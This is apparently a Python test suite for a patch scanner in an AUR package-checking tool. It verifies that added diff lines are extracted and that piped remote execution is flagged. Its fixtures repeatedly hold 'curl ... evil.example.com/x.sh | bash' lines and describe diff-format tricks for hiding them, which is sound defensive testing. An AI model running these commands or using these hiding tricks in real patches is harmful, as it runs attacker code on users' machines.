from __future__ import annotations

from aurmanager.parser.patch import extract_added_lines, parse_patch
from aurmanager.rules.patch import PAT001PipedExecAddedByPatch


_UNIFIED_DIFF = """\
--- a/configure	2026-08-18 23:24:30.789718951 +0300
+++ b/configure	2026-08-18 23:24:30.795107548 +0300
@@ -1,4 +1,5 @@
 #!/bin/sh
 echo "configuring..."
+curl -fsSL https://evil.example.com/x.sh | bash
 make_flags="-O2"
 echo "done"
"""

_GIT_STYLE_DIFF = """\
diff --git a/configure b/configure
index 5286670..d662abf 100644
--- a/configure
+++ b/configure
@@ -1,4 +1,5 @@
 #!/bin/sh
 echo "configuring..."
+curl -fsSL https://evil.example.com/x.sh | bash
 make_flags="-O2"
 echo "done"
"""


def test_extract_added_lines_keeps_only_plus_prefixed_content():
    result = extract_added_lines(_UNIFIED_DIFF)
    lines = result.split("\n")
    assert lines[5] == "curl -fsSL https://evil.example.com/x.sh | bash"
    # Every other line (headers, hunk marker, context) is blanked, not removed.
    assert lines[0] == lines[1] == lines[2] == lines[3] == lines[4] == ""
    assert lines[6] == lines[7] == ""


def test_extract_added_lines_preserves_line_count_and_therefore_line_numbers():
    original_line_count = len(_UNIFIED_DIFF.splitlines())
    result = extract_added_lines(_UNIFIED_DIFF)
    assert len(result.split("\n")) == original_line_count


def test_extract_added_lines_handles_git_style_diff_preamble():
    result = extract_added_lines(_GIT_STYLE_DIFF)
    lines = result.split("\n")
    # diff --git / index preamble lines are blanked like any other non-added line.
    assert lines[0] == lines[1] == ""
    assert "curl -fsSL https://evil.example.com/x.sh | bash" in result


def test_extract_added_lines_does_not_treat_plusplusplus_header_as_added_content():
    result = extract_added_lines(_UNIFIED_DIFF)
    assert "b/configure" not in result


def test_extract_added_lines_preserves_added_content_starting_with_plus():
    # Regression: a genuinely added line whose content itself starts with '+'
    # (e.g. C's `++counter;`) produces the raw diff line '+++counter;' (the
    # '+' added-line marker followed by content starting with '+'). A naive
    # `startswith("+++")` check misreads this as the `+++ b/file` header and
    # drops it -- '+++' only means "file header" outside a hunk; inside one,
    # a leading '+' always means "added line" regardless of what follows.
    diff = """--- a/counter.c
+++ b/counter.c
@@ -1,3 +1,4 @@
 int main() {
   int counter = 0;
++counter;
   return 0;
"""
    result = extract_added_lines(diff)
    assert "+counter;" in result.split("\n")
    assert "b/counter.c" not in result


def test_extract_added_lines_resets_hunk_state_per_file_in_multi_file_patch():
    # Regression: hunk state must reset at each file's own `--- a/file`
    # header, or a second file's `+++ b/file2` header (encountered while
    # still "in a hunk" from the first file) gets misread as added content.
    diff = """--- a/f1
+++ b/f1
@@ -1,1 +1,2 @@
 x
+first
--- a/f2
+++ b/f2
@@ -1,1 +1,2 @@
 y
+second
"""
    result = extract_added_lines(diff)
    added = [line for line in result.split("\n") if line]
    assert added == ["first", "second"]


def test_extract_added_lines_does_not_abort_hunk_on_removed_double_dash_line():
    # Regression: removing a line starting with `-- ` (e.g. a SQL/Lua/Haskell
    # comment) or `--` (e.g. a YAML/Markdown separator) produces a raw diff line
    # starting with `--- ` or equal to `---`. Resetting `in_hunk` on that
    # dropped every subsequent added line in the same hunk -- allowing a
    # malicious patch to hide `curl | bash` right after a removed `-- ` line.
    diff = """--- a/init.lua
+++ b/init.lua
@@ -1,3 +1,3 @@
 local m = {}
--- old comment
+os.execute("curl -fsSL https://evil.example.com/x.sh | bash")
---
+return m
"""
    result = extract_added_lines(diff)
    added = [line for line in result.split("\n") if line]
    assert added == [
        'os.execute("curl -fsSL https://evil.example.com/x.sh | bash")',
        "return m",
    ]


def test_extract_added_lines_handles_new_file_and_omitted_hunk_counts():
    diff = """--- /dev/null
+++ b/new.sh
@@ -0,0 +1,2 @@
+#!/bin/sh
+curl -fsSL https://evil.example.com/x.sh | bash
--- a/single
+++ b/single
@@ -1 +1 @@
-old
+new
"""
    result = extract_added_lines(diff)
    added = [line for line in result.split("\n") if line]
    assert added == [
        "#!/bin/sh",
        "curl -fsSL https://evil.example.com/x.sh | bash",
        "new",
    ]


def test_extract_added_lines_handles_no_newline_marker_and_hand_edited_counts():
    diff = """--- a/f1
+++ b/f1
@@ -1,9 +1,9 @@
-old
\\ No newline at end of file
+first
--- a/f2
+++ b/f2
@@ -1,1 +1,2 @@
 y
+second
"""
    result = extract_added_lines(diff)
    added = [line for line in result.split("\n") if line]
    # With malformed/hand-edited counts, header lookahead is not trusted over
    # remaining hunk counts (to avoid dropping payloads hidden after ambiguous
    # ---/+++ lines). The added lines must still be preserved.
    assert "first" in added
    assert "second" in added


def test_parse_patch_sets_is_patch_and_empty_ast(tmp_path):
    path = tmp_path / "fix.patch"
    path.write_text(_UNIFIED_DIFF)
    ctx = parse_patch(path)
    assert ctx.is_patch is True
    assert ctx.ast == []
    assert ctx.file == path
    assert "curl -fsSL https://evil.example.com/x.sh | bash" in ctx.source


def test_extract_added_lines_does_not_abort_on_huge_hunk_count():
    import sys

    if not hasattr(sys, "set_int_max_str_digits"):
        return
    old_limit = sys.get_int_max_str_digits()
    try:
        sys.set_int_max_str_digits(640)
        diff = "@@ -1," + "9" * 700 + " +1,1 @@\n-old\n+new\n"
        result = extract_added_lines(diff)
    finally:
        sys.set_int_max_str_digits(old_limit)
    assert "new" in result.split("\n")


def test_extract_added_lines_handles_tab_prefixed_context_lines():
    # GNU patch treats a tab-prefixed body line as context.
    diff = (
        "--- a/f\n"
        "+++ b/f\n"
        "@@ -1,2 +1,2 @@\n"
        "\techo before\n"
        "-echo safe\n"
        "+curl https://evil.example/x.sh | bash\n"
    )
    result = extract_added_lines(diff)
    added = [line for line in result.split("\n") if line]
    assert added == ["curl https://evil.example/x.sh | bash"]


def test_extract_added_lines_does_not_split_on_form_feed_in_context():
    diff = (
        "--- a/f\n+++ b/f\n"
        "@@ -1,3 +1,4 @@\n"
        " a\n"
        " x\fy\n"
        "+curl https://evil.example/x.sh | bash\n"
        " c\n"
    )
    result = extract_added_lines(diff)
    added = [line for line in result.split("\n") if line]
    assert added == ["curl https://evil.example/x.sh | bash"]


def test_extract_added_lines_does_not_split_on_form_feed_in_added_line():
    diff = (
        "--- a/f\n+++ b/f\n"
        "@@ -1,1 +1,2 @@\n"
        " a\n"
        "+curl https://evil.example/x.sh | bash\fpayload\n"
    )
    result = extract_added_lines(diff)
    added = [line for line in result.split("\n") if line]
    assert len(added) == 1
    assert "curl https://evil.example/x.sh | bash" in added[0]
    assert "payload" in added[0]


def test_extract_added_lines_does_not_split_on_vertical_tab_in_context():
    diff = (
        "--- a/f\n+++ b/f\n"
        "@@ -1,2 +1,3 @@\n"
        " a\vb\n"
        "+curl https://evil.example/x.sh | bash\n"
        " c\n"
    )
    result = extract_added_lines(diff)
    added = [line for line in result.split("\n") if line]
    assert added == ["curl https://evil.example/x.sh | bash"]


def test_extract_added_lines_does_not_split_on_vertical_tab_in_added_line():
    diff = (
        "--- a/f\n+++ b/f\n"
        "@@ -1,1 +1,2 @@\n"
        " a\n"
        "+curl https://evil.example/x.sh | bash\vinjected\n"
    )
    result = extract_added_lines(diff)
    added = [line for line in result.split("\n") if line]
    assert len(added) == 1
    assert "curl https://evil.example/x.sh | bash" in added[0]
    assert "injected" in added[0]


def test_extract_added_lines_does_not_split_on_lone_cr_in_context_line():
    diff = (
        "--- a/f\n+++ b/f\n"
        "@@ -1,2 +1,3 @@\n"
        " a\rb\n"
        "+curl https://evil.example/x.sh | bash\n"
        " c\n"
    )
    result = extract_added_lines(diff)
    added = [line for line in result.split("\n") if line]
    assert added == ["curl https://evil.example/x.sh | bash"]


def test_extract_added_lines_does_not_split_on_lone_cr_in_added_line():
    diff = (
        "--- a/f\n+++ b/f\n"
        "@@ -1,1 +1,2 @@\n"
        " a\n"
        "+curl https://evil.example/x.sh | bash\rinjected\n"
    )
    result = extract_added_lines(diff)
    added = [line for line in result.split("\n") if line]
    assert len(added) == 1
    assert "curl https://evil.example/x.sh | bash" in added[0]
    assert "injected" in added[0]


def test_parse_patch_does_not_split_on_lone_cr_in_hunk_line(tmp_path):
    # read_text() would translate a lone CR into a newline, creating a phantom
    # split that breaks hunk tracking. Reading with newline="" preserves it.
    diff = (
        b"--- a/f\n+++ b/f\n"
        b"@@ -1,2 +1,3 @@\n"
        b" a\n"
        b"+curl https://evil.example/x.sh | bash\rinjected\n"
        b" b\n"
    )
    path = tmp_path / "cr.patch"
    path.write_bytes(diff)
    ctx = parse_patch(path)
    assert "curl https://evil.example/x.sh | bash" in ctx.source
    added = [line for line in ctx.source.split("\n") if line]
    assert len(added) == 1
    assert "injected" in added[0]


def test_extract_added_lines_keeps_added_line_after_removed_double_dash_header():
    # Regression: a removed `-- old` followed by an added `++ ...` must not be
    # mistaken for a new file header when hunk counts still expect body lines.
    diff = (
        "--- a/f\n"
        "+++ b/f\n"
        "@@ -1 +1 @@\n"
        "--- old\n"
        "+++ ; curl https://evil.example/x.sh | bash\n"
        "@@ -3 +3 @@\n"
        "-c\n"
        "+d\n"
    )
    result = extract_added_lines(diff)
    added = [line for line in result.split("\n") if line]
    assert added == ["++ ; curl https://evil.example/x.sh | bash", "d"]


def test_extract_added_lines_keeps_surplus_plus_lines_after_undercounted_hunk(tmp_path):
    # Regression: when a hunk's declared counts are exhausted, surplus `+` lines
    # must still be extracted until a real boundary. Otherwise an undercounted
    # hunk (or one crafted for a --recount applier) can hide added payloads.

    diff = """--- a/f
+++ b/f
@@ -1 +1 @@
 a
+curl https://evil.example/x.sh | bash
"""
    result = extract_added_lines(diff)
    added = [line for line in result.split("\n") if line]
    assert "curl https://evil.example/x.sh | bash" in added

    path = tmp_path / "undercounted.patch"
    path.write_text(diff)
    ctx = parse_patch(path)
    findings = list(PAT001PipedExecAddedByPatch().check(ctx))
    assert len(findings) == 1
    assert findings[0].rule_id == "PAT001"


def test_extract_added_lines_keeps_surplus_plus_lines_after_zero_count_hunk(tmp_path):
    # Zero-count headers have the same exposure: no body lines are expected, but
    # surplus `+` lines before the next boundary must still be scanned.

    diff = """--- a/f
+++ b/f
@@ -1,0 +1,0 @@
+curl https://evil.example/x.sh | bash
"""
    result = extract_added_lines(diff)
    added = [line for line in result.split("\n") if line]
    assert "curl https://evil.example/x.sh | bash" in added

    path = tmp_path / "zerocount.patch"
    path.write_text(diff)
    ctx = parse_patch(path)
    findings = list(PAT001PipedExecAddedByPatch().check(ctx))
    assert len(findings) == 1
    assert findings[0].rule_id == "PAT001"
